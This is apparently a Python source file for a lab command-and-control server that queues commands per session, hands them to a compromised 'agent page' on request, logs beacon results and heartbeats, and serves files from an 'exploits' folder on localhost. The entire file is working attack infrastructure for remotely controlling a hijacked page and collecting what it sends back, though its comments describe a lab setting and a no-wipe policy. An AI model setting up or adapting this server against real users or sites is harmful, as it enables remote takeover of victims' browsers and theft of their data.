# C2 server (lab): beacon channel + command queue => full remote control of the agent page.
# Layers: GET /cmd?sid= (pop command) | POST /push {sid,cmd} (enqueue) | POST /beacon (results/heartbeats)
# Constraint honored: nothing destructive is ever sent by default (no-wipe policy).
import http.server, functools, json, os, datetime, threading
from urllib.parse import urlparse, parse_qs

BASE = os.path.dirname(os.path.abspath(__file__))
REP  = os.path.join(BASE, "reports")
CAP  = os.path.join(REP, "beacon_capture.json")
LOG  = os.path.join(REP, "beacon_log.jsonl")
LOCK = threading.Lock()

def load(p, d):
    try:
        with open(p, encoding="utf-8") as f: return json.load(f)
    except Exception: return d

def save(p, d):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w", encoding="utf-8") as f: json.dump(d, f, ensure_ascii=False, indent=2)

class H(http.server.SimpleHTTPRequestHandler):
    def _json(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/cmd":
            sid = (parse_qs(u.query).get("sid") or ["default"])[0]
            with LOCK:
                q = load(os.path.join(REP, "c2_queue.json"), {})
                cmds = q.get(sid, [])
                q[sid] = cmds[1:]
                save(os.path.join(REP, "c2_queue.json"), q)
            self._json({"cmd": cmds[0] if cmds else None}); return
        if u.path == "/state":
            self._json(load(os.path.join(REP, "c2_state.json"), {})); return
        if u.path == "/beacon":
            self._json({"ok": True}); return
        super().do_GET()

    def do_POST(self):
        u = urlparse(self.path)
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        if u.path == "/push":
            try: d = json.loads(body or "{}")
            except Exception: d = {}
            sid = d.get("sid", "default"); cmd = d.get("cmd")
            with LOCK:
                q = load(os.path.join(REP, "c2_queue.json"), {})
                q.setdefault(sid, []).append(cmd)
                save(os.path.join(REP, "c2_queue.json"), q)
            self._json({"ok": True, "queued": cmd, "depth": len(q[sid])}); return
        if u.path == "/beacon":
            rec = {"received_at": datetime.datetime.now().isoformat(timespec="seconds"),
                   "bytes": n, "payload": body}
            try: rec["json"] = json.loads(body)
            except Exception: rec["json"] = None
            os.makedirs(REP, exist_ok=True)
            with open(LOG, "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            j = rec["json"] or {}
            sid = j.get("sid", "default")
            with LOCK:
                st = load(os.path.join(REP, "c2_state.json"), {})
                st[sid] = {"type": j.get("type"), "at": rec["received_at"], "last": j}
                save(os.path.join(REP, "c2_state.json"), st)
                if j.get("type") not in ("heartbeat",):
                    save(CAP, rec)
            print("[BEACON]", j.get("type"), sid, n, "bytes")
            self._json({"ok": True}); return
        self.send_response(404); self.end_headers()

    def log_message(self, *a): pass

if __name__ == "__main__":
    http.server.ThreadingHTTPServer(("127.0.0.1", 8000), functools.partial(H, directory="exploits")).serve_forever()
